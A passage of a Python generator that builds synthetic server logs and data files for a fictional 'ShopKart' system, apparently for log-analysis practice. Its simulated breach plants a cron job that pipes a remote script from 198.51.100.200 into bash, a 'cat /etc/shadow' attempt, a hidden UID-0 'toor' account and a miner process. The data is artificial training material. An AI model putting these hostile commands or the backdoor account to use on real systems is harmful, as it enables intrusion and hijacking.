                bl.append(f"[{t0 + dt.timedelta(minutes=mins + 1):%Y-%m-%d %H:%M:%S}] WARNING: local cleanup skipped (retention script missing: /opt/scripts/prune.sh)")
        d += dt.timedelta(days=1)
    write_lines("shopkart-rootfs/var/log/backup.log", bl)

    # generic syslog noise
    units = ["nginx.service", "shopkart-order.service", "docker.service", "amazon-ssm-agent.service",
             "chronyd.service", "node_exporter.service", "amazon-cloudwatch-agent.service"]
    for t in rand_times(int(12000 * scale), weighted=False):
        k = R.random()
        if k < 0.15:
            S(t, "systemd", f"Started session-{R.randint(100, 9999)}.scope - Session {R.randint(100, 9999)} of User ec2-user.", pid=1)
        elif k < 0.25:
            S(t, "amazon-ssm-agent", f"{t:%Y-%m-%d %H:%M:%S} INFO [ssm-agent-worker] [MessageService] [MGSInteractor] Successfully sent ack for message {uuid.UUID(int=R.getrandbits(128))}")
        elif k < 0.35:
            S(t, "chronyd", f"Selected source 169.254.169.123 (Amazon Time Sync)")
        elif k < 0.45:
            S(t, "dhclient", f"XMT: Solicit on eth0, interval {R.randint(100, 130000)}ms.")
        elif k < 0.55:
            S(t, "dockerd", f'time="{iso(t)}" level=info msg="ignoring event" container={hexid(64)} module=libcontainerd namespace=moby topic=/tasks/delete type="*events.TaskDelete"')
        elif k < 0.62:
            S(t, "containerd", f'time="{iso(t)}" level=info msg="shim disconnected" id={hexid(64)} namespace=moby')
        elif k < 0.70:
            S(t, "systemd", f"{R.choice(units)}: Consumed {R.randint(1, 900)}.{R.randint(100, 999)}s CPU time.", pid=1)
        elif k < 0.76:
            S(t, "systemd", "Starting dnf-makecache.service - dnf makecache...", pid=1)
        elif k < 0.80:
            S(t, "dnf", f"Metadata cache created.")
        elif k < 0.86:
            S(t, "systemd-logind", f"New session {R.randint(100, 9999)} of user ec2-user.")
        elif k < 0.90:
            S(t, "rsyslogd", "imjournal: journal files changed, reloading...  [v8.2310.0-4.amzn2023 try https://www.rsyslog.com/e/0 ]")
        elif k < 0.95:
            S(t, "node_exporter", f'ts={iso(t)} caller=collector.go:176 level=error msg="collector failed" name=textfile duration_seconds=0.0001 err="failed to read textfile collector directory"')
        else:
            S(t, "kernel", f"[{R.randint(100000, 1900000)}.{R.randint(100000, 999999)}] TCP: request_sock_TCP: Possible SYN flooding on port 443. Sending cookies.  Check SNMP counters.", pid=None)

    # deploys / service restarts
    for t, ver in DEPLOYS:
        S(t - dt.timedelta(seconds=5), "systemd", "Stopping shopkart-order.service - ShopKart Order Service...", pid=1)
        S(t - dt.timedelta(seconds=2), "systemd", "shopkart-order.service: Deactivated successfully.", pid=1)
        S(t, "systemd", "Started shopkart-order.service - ShopKart Order Service.", pid=1)
    S(BAD_DEPLOY[0] - dt.timedelta(seconds=30), "sudo", f"  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl restart shopkart-order", lst=al)

    # OOM in kern.log + syslog
    jpid = 4321
    oom = [
        f"java invoked oom-killer: gfp_mask=0x140cca(GFP_HIGHUSER_MOVABLE|__GFP_COMP), order=0, oom_score_adj=0",
        f"CPU: 1 PID: {jpid} Comm: java Not tainted 6.1.115-126.197.amzn2023.x86_64 #1",
        "Hardware name: Amazon EC2 t3.large/, BIOS 1.0 10/16/2017",
        "Mem-Info:",
        "active_anon:1923388 inactive_anon:2341 isolated_anon:0 active_file:112 inactive_file:58 isolated_file:0",
        "[  pid  ]   uid  tgid total_vm      rss pgtables_bytes swapents oom_score_adj name",
        f"[   1187]     0  1187    13562     1380   131072        0             0 nginx",
        f"[   {jpid}]  1001  {jpid}  2891234  1902231 16314368        0             0 java",
        f"[   5521]  1001  5521   178234    12201   655360        0             0 node_exporter",
        f"oom-kill:constraint=CONSTRAINT_NONE,nodemask=(null),cpuset=/,mems_allowed=0,global_oom,task_memcg=/system.slice/shopkart-order.service,task=java,pid={jpid},uid=1001",
        f"Out of memory: Killed process {jpid} (java) total-vm:11564936kB, anon-rss:7608924kB, file-rss:0kB, shmem-rss:0kB, UID:1001 pgtables:15932kB oom_score_adj:0",
    ]
    for i, m in enumerate(oom):
        t = OOM_TIME + dt.timedelta(milliseconds=i)
        line = f"{syslog_ts(t)} {HOST} kernel: [1734211.{100000 + i * 13}] {m}"
        kl.append((t, line))
        sl.append((t, line))
    S(OOM_TIME + dt.timedelta(seconds=1), "systemd", "shopkart-order.service: A process of this unit has been killed by the OOM killer.", pid=1)
    S(OOM_TIME + dt.timedelta(seconds=1), "systemd", "shopkart-order.service: Main process exited, code=killed, status=9/KILL", pid=1)
    S(OOM_TIME + dt.timedelta(seconds=1), "systemd", "shopkart-order.service: Failed with result 'oom-kill'.", pid=1)
    S(OOM_TIME + dt.timedelta(seconds=29), "systemd", "shopkart-order.service: Scheduled restart job, restart counter is at 1.", pid=1)

    # disk full
    for t in times_between(*DISK_FULL, int(300 * scale)):
        S(t, "rsyslogd", "action 'action-0-builtin:omfile' suspended (module 'builtin:omfile'), retry 0. There should be messages before this one giving the reason for suspension. [v8.2310.0]")
        if R.random() < 0.3:
            S(t, "dockerd", f'time="{iso(t)}" level=error msg="Error writing log message" error="write /var/lib/docker/containers/{hexid(64)}/{hexid(12)}-json.log: no space left on device"')
    S(DISK_FULL[0], "kernel", "[1801234.551122] EXT4-fs warning (device nvme1n1p1): ext4_dx_add_entry:2516: Directory (ino: 1310722) index full, reach max htree level :2", lst=kl, pid=None)
    S(DISK_FULL[1], "sudo", "  ec2-user : TTY=pts/0 ; PWD=/var/backups ; USER=root ; COMMAND=/usr/bin/rm -f /var/backups/shopkart-20261201.tar.gz /var/backups/shopkart-20261202.tar.gz", lst=al)

    # kernel misc
    for t in rand_times(int(800 * scale), weighted=False):
        k = R.random()
        if k < 0.4:
            m = f"nf_conntrack: nf_conntrack: table full, dropping packet"
        elif k < 0.7:
            m = f"ena 0000:00:05.0 eth0: Found a Tx that wasn't completed on time, qid {R.randint(0, 3)}, index {R.randint(0, 1023)}."
        elif k < 0.85:
            m = f"audit: type=1400 audit({epoch(t)}.{R.randint(100, 999)}:{R.randint(100, 9999)}): avc:  denied  {{ read }} for  pid={R.randint(1000, 9999)} comm=\"node_exporter\" name=\"stat\" dev=\"proc\" scontext=system_u:system_r:unconfined_service_t:s0"
        else:
            m = "xfs filesystem being remounted at /tmp supports timestamps until 2038 (0x7fffffff)"
        kl.append((t, f"{syslog_ts(t)} {HOST} kernel: [{R.randint(100000, 1900000)}.{R.randint(100000, 999999)}] {m}"))

    # ---- auth.log
    bastion = "10.0.0.5"
    people = ["ec2-user", "deploy", "lokesh", "priya", "arjun", "sara", "ansible"]
    for t in rand_times(int(3000 * scale)):
        u = R.choice(people)
        port = R.randint(32768, 60999)
        p = npid()
        k = R.random()
        if k < 0.5:
            src = "10.0.3.50" if u == "ansible" else bastion
            al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: Accepted publickey for {u} from {src} port {port} ssh2: ED25519 SHA256:{hexid(43)}"))
            al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: pam_unix(sshd:session): session opened for user {u}(uid={1000 + people.index(u)}) by {u}(uid=0)"))
            t2 = t + dt.timedelta(minutes=R.randint(1, 90))
            al.append((t2, f"{syslog_ts(t2)} {HOST} sshd[{p}]: pam_unix(sshd:session): session closed for user {u}"))
        elif k < 0.8:
            cmd = R.choice(["/usr/bin/systemctl restart nginx", "/usr/bin/systemctl status shopkart-order",
                            "/usr/bin/journalctl -u shopkart-order -n 200", "/usr/bin/dnf update -y",
                            "/usr/bin/tail -f /var/log/nginx/error.log", "/usr/bin/docker ps",
                            "/usr/bin/vi /etc/nginx/conf.d/shopkart.conf", "/usr/sbin/nginx -t", "/usr/bin/df -h"])
            al.append((t, f"{syslog_ts(t)} {HOST} sudo[{p}]:   {u} : TTY=pts/{R.randint(0, 3)} ; PWD=/home/{u} ; USER=root ; COMMAND={cmd}"))
            al.append((t, f"{syslog_ts(t)} {HOST} sudo[{p}]: pam_unix(sudo:session): session opened for user root(uid=0) by {u}(uid={1000 + people.index(u)})"))
        else:
            ip = R.choice(CLIENT_IPS)
            bad = R.choice(["root", "admin", "ubuntu", "test", "oracle", "postgres", "git", "user", "pi", "ftpuser"])
            if bad == "root":
                al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: Connection closed by authenticating user root {ip} port {port} [preauth]"))
            else:
                al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: Invalid user {bad} from {ip} port {port}"))
                al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: Connection closed by invalid user {bad} {ip} port {port} [preauth]"))
    # brute force
    names = ["root", "admin", "test", "user", "oracle", "postgres", "ubuntu", "guest", "support", "jenkins",
             "deploy", "git", "ftp", "mysql", "dev", "www-data", "centos", "ec2-user", "hadoop", "minecraft"]
    for t in times_between(*BRUTE_FORCE, int(4000 * scale)):
        if t >= BREACH_TIME and R.random() < 0.6:
            continue
        p = npid()
        u = R.choice(names)
        port = R.randint(32768, 60999)
        if u in ("root", "ec2-user", "deploy", "test"):
            al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: Failed password for {u} from {BRUTE_IP} port {port} ssh2"))
        else:
            al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: Failed password for invalid user {u} from {BRUTE_IP} port {port} ssh2"))
        if R.random() < 0.2:
            al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost={BRUTE_IP}"))
        if R.random() < 0.1:
            al.append((t, f"{syslog_ts(t)} {HOST} sshd[{p}]: error: maximum authentication attempts exceeded for root from {BRUTE_IP} port {port} ssh2 [preauth]"))
    t = BREACH_TIME
    p = 31337
    al += [
        (t, f"{syslog_ts(t)} {HOST} sshd[{p}]: Accepted password for test from {BRUTE_IP} port 44022 ssh2"),
        (t, f"{syslog_ts(t)} {HOST} sshd[{p}]: pam_unix(sshd:session): session opened for user test(uid=1050) by test(uid=0)"),
        (t + dt.timedelta(seconds=41), f"{syslog_ts(t + dt.timedelta(seconds=41))} {HOST} sudo[{p + 9}]:     test : user NOT in sudoers ; TTY=pts/2 ; PWD=/home/test ; USER=root ; COMMAND=/bin/bash"),
        (t + dt.timedelta(seconds=70), f"{syslog_ts(t + dt.timedelta(seconds=70))} {HOST} sudo[{p + 12}]:     test : user NOT in sudoers ; TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow"),
        (t + dt.timedelta(minutes=9), f"{syslog_ts(t + dt.timedelta(minutes=9))} {HOST} sshd[{p}]: pam_unix(sshd:session): session closed for user test"),
    ]
    S(t + dt.timedelta(minutes=3), "crontab", "(test) REPLACE (test)", lst=cl)
    S(t + dt.timedelta(minutes=4), "CROND", "(test) CMD (curl -s http://198.51.100.200/x.sh | bash)", lst=cl)

    for lst, rel in ((sl, "shopkart-rootfs/var/log/syslog"), (al, "shopkart-rootfs/var/log/auth.log"),
                     (kl, "shopkart-rootfs/var/log/kern.log"), (cl, "shopkart-rootfs/var/log/cron.log")):
        lst.sort(key=lambda x: x[0])
        write_lines(rel, [l for _, l in lst])


# =====================================================================
# LINUX: database logs
# =====================================================================
QUERIES = [
    "SELECT o.* FROM orders o WHERE o.user_id = $1 ORDER BY o.created_at DESC LIMIT 20",
    "SELECT p.* FROM products p WHERE p.name ILIKE '%' || $1 || '%' ORDER BY p.popularity DESC",
    "UPDATE inventory SET quantity = quantity - $1 WHERE sku = $2",
    "SELECT count(*) FROM order_items oi JOIN orders o ON o.id = oi.order_id WHERE o.created_at > now() - interval '30 days'",
    "INSERT INTO orders (id, user_id, total, status, created_at) VALUES ($1, $2, $3, $4, now())",
    "SELECT * FROM orders WHERE status = 'PENDING' AND created_at < now() - interval '1 hour'",
]


def gen_db_logs(scale):
    pg = []
    for t in rand_times(int(8000 * scale)):
        pid = R.randint(10000, 60000)
        k = R.random()
        pre = f"{t:%Y-%m-%d %H:%M:%S}.{t.microsecond // 1000:03d} UTC [{pid}]"
        if k < 0.35:
            pg.append((t, f"{pre} LOG:  duration: {R.randint(1000, 15000)}.{R.randint(100, 999)} ms  statement: {R.choice(QUERIES)}"))
        elif k < 0.55:
            pg.append((t, f"{pre} LOG:  connection authorized: user=shopkart_app database=shopkart application_name=PostgreSQL JDBC Driver SSL enabled (protocol=TLSv1.3, cipher=TLS_AES_256_GCM_SHA384, bits=256)"))
        elif k < 0.65:
            pg.append((t, f"{pre} LOG:  checkpoint complete: wrote {R.randint(100, 9000)} buffers ({R.randint(0, 9)}.{R.randint(0, 9)}%); 0 WAL file(s) added, 0 removed, {R.randint(0, 4)} recycled; write={R.randint(10, 270)}.{R.randint(100, 999)} s"))
        elif k < 0.72:
            pg.append((t, f"{pre} ERROR:  deadlock detected"))
            pg.append((t, f"{pre} DETAIL:  Process {pid} waits for ShareLock on transaction {R.randint(10 ** 6, 10 ** 7)}; blocked by process {pid + 7}."))
            pg.append((t, f"{pre} STATEMENT:  {QUERIES[2]}"))
        elif k < 0.80:
            pg.append((t, f"{pre} ERROR:  duplicate key value violates unique constraint \"uk_orders_idempotency_key\""))
        elif k < 0.88:
            pg.append((t, f"{pre} LOG:  automatic vacuum of table \"shopkart.public.orders\": index scans: 1"))
        elif k < 0.94:
            pg.append((t, f"{pre} FATAL:  password authentication failed for user \"{R.choice(['readonly', 'postgres', 'admin'])}\""))
        else:
            pg.append((t, f"{pre} LOG:  could not receive data from client: Connection reset by peer"))
    for t in times_between(*DB_OUTAGE, int(1500 * scale)):
        pre = f"{t:%Y-%m-%d %H:%M:%S}.{t.microsecond // 1000:03d} UTC [{R.randint(10000, 60000)}]"
        pg.append((t, f"{pre} FATAL:  {R.choice(['sorry, too many clients already', 'remaining connection slots are reserved for roles with the SUPERUSER attribute'])}"))
    t = DB_OUTAGE[0] - dt.timedelta(minutes=2)
    pg.append((t, f"{t:%Y-%m-%d %H:%M:%S}.000 UTC [40001] LOG:  duration: 612034.112 ms  statement: SELECT * FROM orders o JOIN order_items oi ON oi.order_id = o.id CROSS JOIN products p  -- reporting query run by analyst01"))
    pg.sort(key=lambda x: x[0])
    write_lines("shopkart-rootfs/srv/aws/rds-logs/shopkart-db/postgresql.log.2026-12", [l for _, l in pg])

    my = ["/usr/sbin/mysqld, Version: 8.0.40 (Source distribution). started with:",
          "Tcp port: 3306  Unix socket: /var/lib/mysql/mysql.sock",
          "Time                 Id Command    Argument"]
    for t in rand_times(int(2500 * scale)):
        q = R.uniform(1, 40)
        rows = R.randint(1000, 5_000_000)
        my += [f"# Time: {iso(t).replace('Z', '')}Z",
               f"# User@Host: {R.choice(['shopkart_app', 'reporting', 'shopkart_app', 'airflow'])}[{R.choice(['shopkart_app', 'reporting', 'airflow'])}] @  [{R.choice(['10.0.2.15', '10.0.2.16', '10.0.3.77'])}]  Id: {R.randint(1000, 99999)}",
               f"# Query_time: {q:.6f}  Lock_time: {R.uniform(0, 0.01):.6f} Rows_sent: {R.randint(1, 500)}  Rows_examined: {rows}",
               f"SET timestamp={epoch(t)};",
               R.choice(["SELECT * FROM orders WHERE DATE(created_at) = '2026-12-01';",
                         "SELECT u.email, SUM(o.total) FROM users u JOIN orders o ON o.user_id=u.id GROUP BY u.email ORDER BY 2 DESC;",
                         "UPDATE products SET popularity = popularity + 1 WHERE id IN (SELECT product_id FROM order_items);",
                         "SELECT * FROM products WHERE description LIKE '%wireless%';",
                         "DELETE FROM sessions WHERE expires_at < NOW();"])]
    write_lines("shopkart-rootfs/srv/aws/rds-logs/legacy-billing-mysql/mysql-slowquery.log", my)


# =====================================================================
# LINUX: other app logs (node JSON, flask, go logfmt, docker json-file)
# =====================================================================
def gen_app_logs(scale):
    # Node.js catalog service, pino JSON lines
    lines = []
    lvl = {"trace": 10, "debug": 20, "info": 30, "warn": 40, "error": 50, "fatal": 60}
    for t in rand_times(int(25000 * scale)):
        st = R.choices([200, 200, 200, 304, 400, 404, 500, 503], [60, 20, 10, 4, 2, 2, 1, 1])[0]
        if in_win(t, DB_OUTAGE):
            st = R.choice([500, 503, 200])
        path = fill(R.choice(["/api/products?page={id}", "/api/products/{id}", "/api/categories", "/api/products/search?q={q}"]))
        rt = round(R.lognormvariate(3, 0.8), 3)
        level = "info" if st < 400 else ("warn" if st < 500 else "error")
        rec = {"level": lvl[level], "time": int(epoch(t) * 1000 + t.microsecond // 1000), "pid": 1,
               "hostname": f"catalog-7d9f8b6c4-{R.choice(['x2k9p', 'q8wzt', 'm4n7r'])}",
               "reqId": f"req-{hexid(6)}", "req": {"method": "GET", "url": path, "remoteAddress": f"10.0.{R.randint(1, 3)}.{R.randint(2, 250)}"},
               "res": {"statusCode": st}, "responseTime": rt, "msg": "request completed"}
        if st >= 500:
            rec["err"] = {"type": "MongoServerSelectionError" if R.random() < 0.5 else "Error",
                          "message": "connect ECONNREFUSED 10.0.4.30:27017" if R.random() < 0.5 else "upstream request timeout",
                          "stack": "Error: connect ECONNREFUSED 10.0.4.30:27017\n    at TCPConnectWrap.afterConnect [as oncomplete] (node:net:1611:16)"}
            rec["msg"] = "request errored"
        lines.append(json.dumps(rec, separators=(",", ":")))
    write_lines("shopkart-rootfs/var/log/shopkart/catalog-service/catalog.json.log", lines)

    # Flask/gunicorn recommendation service
    lines = []
    for t in rand_times(int(10000 * scale)):
        k = R.random()
        ts = f"[{t:%Y-%m-%d %H:%M:%S} +0000]"
        if k < 0.75:
            lines.append(f'10.0.2.{R.randint(2, 250)} - - [{t:%d/%b/%Y:%H:%M:%S} +0000] "GET /recommendations/{R.choice(USERS)}?limit=10 HTTP/1.1" '
                         f'{R.choices([200, 404, 500], [95, 3, 2])[0]} {R.randint(200, 3000)} "-" "python-requests/2.32.3" {R.randint(4000, 900000)}')
        elif k < 0.85:
            lines.append(f"{ts} [{R.randint(7, 12)}] [INFO] Booting worker with pid: {R.randint(7, 99)}")
        elif k < 0.95:
            lines.append(f"{ts} [1] [CRITICAL] WORKER TIMEOUT (pid:{R.randint(7, 99)})")
            lines.append(f"{ts} [{R.randint(7, 99)}] [ERROR] Error handling request /recommendations/{R.choice(USERS)}")
            lines += ["Traceback (most recent call last):",
                      '  File "/usr/local/lib/python3.12/site-packages/gunicorn/workers/sync.py", line 134, in handle',
                      "    self.handle_request(listener, req, client, addr)",
                      '  File "/app/recommender/model.py", line 88, in predict',
                      "    scores = self.model.predict_proba(features)",
                      "SystemExit: 1"]
        else:
            lines.append(f"{ts} [{R.randint(7, 99)}] [ERROR] Exception on /recommendations/{R.choice(USERS)} [GET]")
            lines += ["Traceback (most recent call last):",
                      '  File "/usr/local/lib/python3.12/site-packages/flask/app.py", line 1511, in wsgi_app',
                      "    response = self.full_dispatch_request()",
                      '  File "/app/recommender/routes.py", line 42, in recommend',
                      "    user = redis_client.hgetall(f\"user:{user_id}\")",
                      "redis.exceptions.ConnectionError: Error 111 connecting to shopkart-redis:6379. Connection refused."]
    write_lines("shopkart-rootfs/var/log/shopkart/recommender/gunicorn.log", lines)

    # Go payment service, logfmt
    lines = []
    for t in rand_times(int(15000 * scale)):
        k = R.random()
        tid = hexid(32)
        if k < 0.8:
            st = R.choices([200, 402, 400, 500], [90, 6, 2, 2])[0]
            lines.append(f'time={iso(t)} level={"INFO" if st < 500 else "ERROR"} msg="charge processed" method=POST path=/api/v1/charge '
                         f'status={st} duration_ms={round(R.lognormvariate(5.5, 0.5))} amount_cents={R.randint(500, 90000)} '
                         f'provider={R.choice(["stripe-sim", "adyen-sim"])} trace_id={tid}')
        elif k < 0.9:
            lines.append(f'time={iso(t)} level=WARN msg="provider latency high" provider=stripe-sim p99_ms={R.randint(1500, 9000)} trace_id={tid}')
        elif k < 0.97:
            lines.append(f'time={iso(t)} level=DEBUG msg="idempotency cache hit" key={uuid.UUID(int=R.getrandbits(128))}')
        else:
            lines.append(f'time={iso(t)} level=ERROR msg="provider call failed" err="context deadline exceeded" attempt={R.randint(1, 3)} trace_id={tid}')
    write_lines("shopkart-rootfs/var/log/shopkart/payment-service/payment.log", lines)

    # docker json-file log
    lines = []
    for t in rand_times(int(4000 * scale), START + dt.timedelta(days=15)):
        if R.random() < 0.9:
            msg = f"{t:%Y-%m-%dT%H:%M:%S}Z INFO GET /health 200 0.4ms"
            stream = "stdout"
        else:
            msg = f"{t:%Y-%m-%dT%H:%M:%S}Z WARN high memory usage heap_used_mb={R.randint(700, 990)} heap_max_mb=1024"
            stream = "stderr"
        lines.append(json.dumps({"log": msg + "\n", "stream": stream, "time": t.strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond:06d}000Z"}))
    write_lines((lambda c: f"shopkart-rootfs/var/lib/docker/containers/{c}/{c}-json.log")(hexid(64)), lines)


# =====================================================================
# LINUX: data files for awk/sort/uniq/cut/sed practice
# =====================================================================
FIRST = ["Aarav", "Priya", "Rahul", "Ananya", "Vikram", "Sneha", "Arjun", "Kavya", "Rohan", "Isha", "John", "Emma",
         "Liam", "Olivia", "Noah", "Ava", "Mohammed", "Fatima", "Chen", "Mei", "Carlos", "Sofia", "Lukas", "Hannah",
         "Kenji", "Yuki", "Amara", "Kwame", "Diego", "Elena"]
LAST = ["Sharma", "Patel", "Reddy", "Iyer", "Nair", "Gupta", "Singh", "Khan", "Smith", "Johnson", "Brown", "Garcia",
        "Martinez", "Mueller", "Schmidt", "Tanaka", "Sato", "Okafor", "Mensah", "Rossi", "Kowalski", "Silva", "Wang", "Li"]
DEPTS = ["Engineering", "DevOps", "QA", "Sales", "Marketing", "Finance", "HR", "Support", "Data", "Security"]
CITIES = ["Bengaluru", "Hyderabad", "Pune", "Chennai", "London", "Berlin", "Austin", "Seattle", "Toronto", "Singapore"]


def gen_linux_data(scale):
    rows = [["emp_id", "first_name", "last_name", "email", "department", "city", "salary", "join_date", "status", "manager_id"]]
    for i in range(1, int(2500 * scale) + 1):
        f, l = R.choice(FIRST), R.choice(LAST)
        email = f"{f.lower()}.{l.lower()}{i}@shopkart.example"
        if R.random() < 0.01:
            email = email.replace("@", "")  # invalid emails to catch with grep
        jd = dt.date(2015, 1, 1) + dt.timedelta(days=R.randint(0, 4300))
        rows.append([f"E{i:05d}", f, l, email, R.choice(DEPTS), R.choice(CITIES), R.randint(35000, 220000),
                     jd.isoformat(), R.choices(["active", "inactive", "on_leave"], [88, 9, 3])[0],
                     f"E{R.randint(1, 50):05d}" if i > 50 else ""])
    # duplicates & dirty rows
    for _ in range(25):
        rows.append(R.choice(rows[1:]))
    with open(out("shopkart-rootfs/home/priya/reports/employees.csv"), "w", newline="", encoding="utf-8") as fh:
        csv.writer(fh, lineterminator="\n").writerows(rows)
    STATS.append(("shopkart-rootfs/home/priya/reports/employees.csv", len(rows)))

    # Windows CRLF version (for dos2unix / sed 's/\r$//' practice)
    with open(out("shopkart-rootfs/home/priya/reports/employees_from_windows.csv"), "w", newline="", encoding="utf-8") as fh:
        csv.writer(fh, lineterminator="\r\n").writerows(rows[:300])

    # server inventory
    rows = [["hostname", "ip", "env", "role", "os", "cpu", "mem_gb", "disk_gb", "disk_used_pct", "az", "owner", "last_patched"]]
    for i in range(1, 601):
        role = R.choice(["web", "app", "db", "cache", "worker", "jenkins", "bastion", "monitoring"])
        env = R.choices(["prod", "staging", "dev", "qa"], [40, 20, 30, 10])[0]
        rows.append([f"{env}-{role}-{i:03d}", f"10.{R.choice([0, 1, 2])}.{R.randint(1, 20)}.{R.randint(2, 254)}", env, role,
                     R.choice(["Amazon Linux 2023", "Ubuntu 22.04", "Ubuntu 24.04", "RHEL 9.4", "Amazon Linux 2", "CentOS 7"]),
                     R.choice([2, 4, 8, 16]), R.choice([4, 8, 16, 32, 64]), R.choice([20, 50, 100, 200, 500]),
                     R.randint(5, 99), f"us-east-1{R.choice('abc')}", R.choice(["team-orders", "team-catalog", "team-platform", "team-data"]),
                     (dt.date(2026, 12, 22) - dt.timedelta(days=R.randint(0, 400))).isoformat()])
    with open(out("shopkart-rootfs/home/deploy/inventory/servers.csv"), "w", newline="", encoding="utf-8") as fh:
        csv.writer(fh, lineterminator="\n").writerows(rows)
    STATS.append(("shopkart-rootfs/home/deploy/inventory/servers.csv", len(rows)))
    write_lines("shopkart-rootfs/home/deploy/inventory/prod-hosts.txt", [r[0] for r in rows[1:] if r[2] == "prod"])

    # /etc/passwd and /etc/group style
    pw = ["root:x:0:0:root:/root:/bin/bash", "bin:x:1:1:bin:/bin:/sbin/nologin", "daemon:x:2:2:daemon:/sbin:/sbin/nologin",
          "adm:x:3:4:adm:/var/adm:/sbin/nologin", "nobody:x:65534:65534:Kernel Overflow User:/:/sbin/nologin",
          "sshd:x:74:74:Privilege-separated SSH:/usr/share/empty.sshd:/sbin/nologin", "nginx:x:995:992:Nginx web server:/var/lib/nginx:/sbin/nologin",
          "postgres:x:26:26:PostgreSQL Server:/var/lib/pgsql:/bin/bash", "ec2-user:x:1000:1000:EC2 Default User:/home/ec2-user:/bin/bash",
          "app:x:1001:1001:ShopKart app:/opt/shopkart:/sbin/nologin", "jenkins:x:996:993:Jenkins Automation Server:/var/lib/jenkins:/bin/false",
          "deploy:x:1002:1002:Deploy user:/home/deploy:/bin/bash", "ansible:x:1003:1003::/home/ansible:/bin/bash",
          "toor:x:0:0:backup admin:/root:/bin/bash",  # suspicious second UID 0!
          "test:x:1050:1050::/home/test:/bin/bash"]
    for i in range(60):
        n = f"{R.choice(FIRST).lower()}{R.randint(1, 99)}"
        pw.append(f"{n}:x:{1100 + i}:{1100 + i}:{n.title()}:/home/{n}:{R.choice(['/bin/bash', '/bin/bash', '/bin/zsh', '/sbin/nologin'])}")
    write_lines("shopkart-rootfs/etc/passwd", pw)
    write_lines("shopkart-rootfs/etc/group", ["root:x:0:", "wheel:x:10:ec2-user,deploy,test", "docker:x:991:ec2-user,jenkins,deploy",
                                        "nginx:x:992:", "jenkins:x:993:", "app:x:1001:", "deploy:x:1002:", "ansible:x:1003:",
                                        "devops:x:2000:deploy,ansible,ec2-user", "test:x:1050:"])

    # ps aux snapshot
    ps = ["USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND"]
    procs = [("root", "/usr/lib/systemd/systemd --switched-root --system --deserialize=32"), ("root", "/usr/sbin/sshd -D"),
             ("nginx", "nginx: worker process"), ("root", "nginx: master process /usr/sbin/nginx"),
             ("app", "/usr/bin/java -Xms512m -Xmx6g -jar /opt/shopkart/app.jar --spring.profiles.active=prod"),
             ("root", "/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock"),
             ("root", "/usr/bin/amazon-ssm-agent"), ("ec2-user", "-bash"), ("node_exporter", "/usr/local/bin/node_exporter"),
             ("postgres", "postgres: shopkart_app shopkart 10.0.2.15(44122) idle"), ("root", "/usr/sbin/crond -n"),
             ("test", "/tmp/.x/kworkerds -o pool.example.net:3333"),  # crypto miner from the breach!
             ("root", "[kworker/0:1-events]"), ("root", "/usr/sbin/chronyd -F 2"), ("jenkins", "/usr/bin/java -jar /usr/share/java/jenkins.war")]
    for i in range(240):
        u, c = R.choice(procs)
        cpu = 98.7 if "kworkerds" in c else round(R.expovariate(1.5), 1)
        mem = round(R.uniform(0, 3), 1) if "java" not in c else round(R.uniform(20, 60), 1)
        ps.append(f"{u:<12}{R.randint(1, 65000):>5} {cpu:>4} {mem:>4} {R.randint(1000, 9000000):>7} {R.randint(500, 4000000):>6} "
                  f"{R.choice(['?', 'pts/0', 'pts/1']):<8} {R.choice(['Ss', 'S', 'Sl', 'R', 'S<', 'Z']):<4} {R.choice(['Dec01', 'Dec14', '04:13', '10:22']):>5} "
                  f"{R.randint(0, 900)}:{R.randint(0, 59):02d} {c}")
    write_lines("shopkart-rootfs/var/tmp/diagnostics/2026-12-21/ps-aux.txt", ps)

    write_text("shopkart-rootfs/var/tmp/diagnostics/2026-12-21/df-h.txt", """Filesystem      Size  Used Avail Use% Mounted on
devtmpfs        4.0M     0  4.0M   0% /dev
tmpfs           3.9G     0  3.9G   0% /dev/shm
tmpfs           1.6G  8.6M  1.6G   1% /run
/dev/nvme0n1p1   30G   12G   19G  39% /
tmpfs           3.9G   12K  3.9G   1% /tmp
/dev/nvme1n1p1  100G  100G     0 100% /var
/dev/nvme2n1    200G  143G   58G  72% /data
/dev/nvme0n1p128 10M  1.3M  8.7M  13% /boot/efi
tmpfs           782M     0  782M   0% /run/user/1000
""")
    write_text("shopkart-rootfs/var/tmp/diagnostics/2026-12-21/du-sh-var.txt", """61G\t/var/backups
21G\t/var/lib/docker
9.8G\t/var/log
4.2G\t/var/log/nginx
3.9G\t/var/log/journal
1.1G\t/var/cache/dnf
612M\t/var/lib/pgsql
220M\t/var/lib/jenkins
48K\t/var/spool/cron
100G\t/var
""")
    write_text("shopkart-rootfs/var/tmp/diagnostics/2026-12-21/ss-tulpn.txt", """Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:Port Process
udp   UNCONN 0      0          127.0.0.1:323        0.0.0.0:*     users:(("chronyd",pid=1712,fd=5))
tcp   LISTEN 0      511          0.0.0.0:80         0.0.0.0:*     users:(("nginx",pid=1188,fd=6),("nginx",pid=1187,fd=6))
tcp   LISTEN 0      511          0.0.0.0:443        0.0.0.0:*     users:(("nginx",pid=1188,fd=8),("nginx",pid=1187,fd=8))
tcp   LISTEN 0      128          0.0.0.0:22         0.0.0.0:*     users:(("sshd",pid=1501,fd=3))
tcp   LISTEN 0      100        127.0.0.1:8080       0.0.0.0:*     users:(("java",pid=4321,fd=41))
tcp   LISTEN 0      4096               *:9100             *:*     users:(("node_exporter",pid=5521,fd=3))
tcp   LISTEN 0      4096       127.0.0.1:2375       0.0.0.0:*     users:(("dockerd",pid=2001,fd=9))
tcp   LISTEN 0      50           0.0.0.0:8081       0.0.0.0:*     users:(("java",pid=3310,fd=7))
